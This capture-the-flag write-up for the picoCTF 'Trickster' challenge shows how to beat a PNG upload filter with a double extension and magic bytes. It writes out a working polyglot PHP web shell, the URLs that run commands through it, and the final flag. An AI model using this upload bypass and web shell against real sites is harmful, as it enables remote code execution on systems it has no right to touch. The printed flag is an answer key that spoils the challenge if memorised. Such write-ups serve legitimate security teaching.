Writeup: Trickster
Category: Web Exploitation Vulnerability: Unrestricted File Upload (Polyglot File) Goal: Bypass PNG validation to upload a PHP web shell and read the flag.

1. Reconnaissance
Upon visiting the site, we see a "PNG processing app."

Hint 1 (robots.txt): Checking /robots.txt reveals two interesting paths:

Disallow: /instructions.txt

Disallow: /uploads/ (This confirms where our files are stored).

Hint 2 (instructions.txt): Checking this file tells us the constraints:

"Make sure the file name contains .png."

"The first few bytes must match the PNG magic bytes."

2. The Exploit Strategy
The server uses PHP (visible in HTTP response headers). To execute code, we need to upload a .php file.

Bypass Filename Filter: The server doesn't check if the file ends in .png, only if it contains it. We can use a double extension: payload.png.php. Apache will execute this as PHP because the final extension is .php.

Bypass Content Filter: We must add the "Magic Bytes" of a PNG file to the very beginning of our PHP script so the server thinks it is an image.

3. The Code (Payload Generation)
You can create the malicious file using a single terminal command. This writes the PNG signature (\x89PNG...) followed by a simple PHP system call.

Run this in your terminal to create the file:

Bash
printf "\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\0\0\0\0\0\0\0<?php system(\$_GET['cmd']); ?>" > payload.png.php
4. Execution Steps
Upload: Go to the website and upload payload.png.php. It should say "File uploaded successfully."

Verify RCE: Navigate to the upload directory to trigger the shell. http://atlas.picoctf.net:PORT/uploads/payload.png.php?cmd=ls

Find the Flag: The standard ls might not show hidden files or files in the parent directory. Use find to look for text files. .../payload.png.php?cmd=find /var/www/html -name "*.txt"

Result: You found /var/www/html/G4ZTCOJYMJSDS.txt.

Capture the Flag: Read the file contents. .../payload.png.php?cmd=cat /var/www/html/G4ZTCOJYMJSDS.txt

5. Final Flag
picoCTF{c3rt!fi3d_Xp3rt_tr1ckst3r_73198bd9}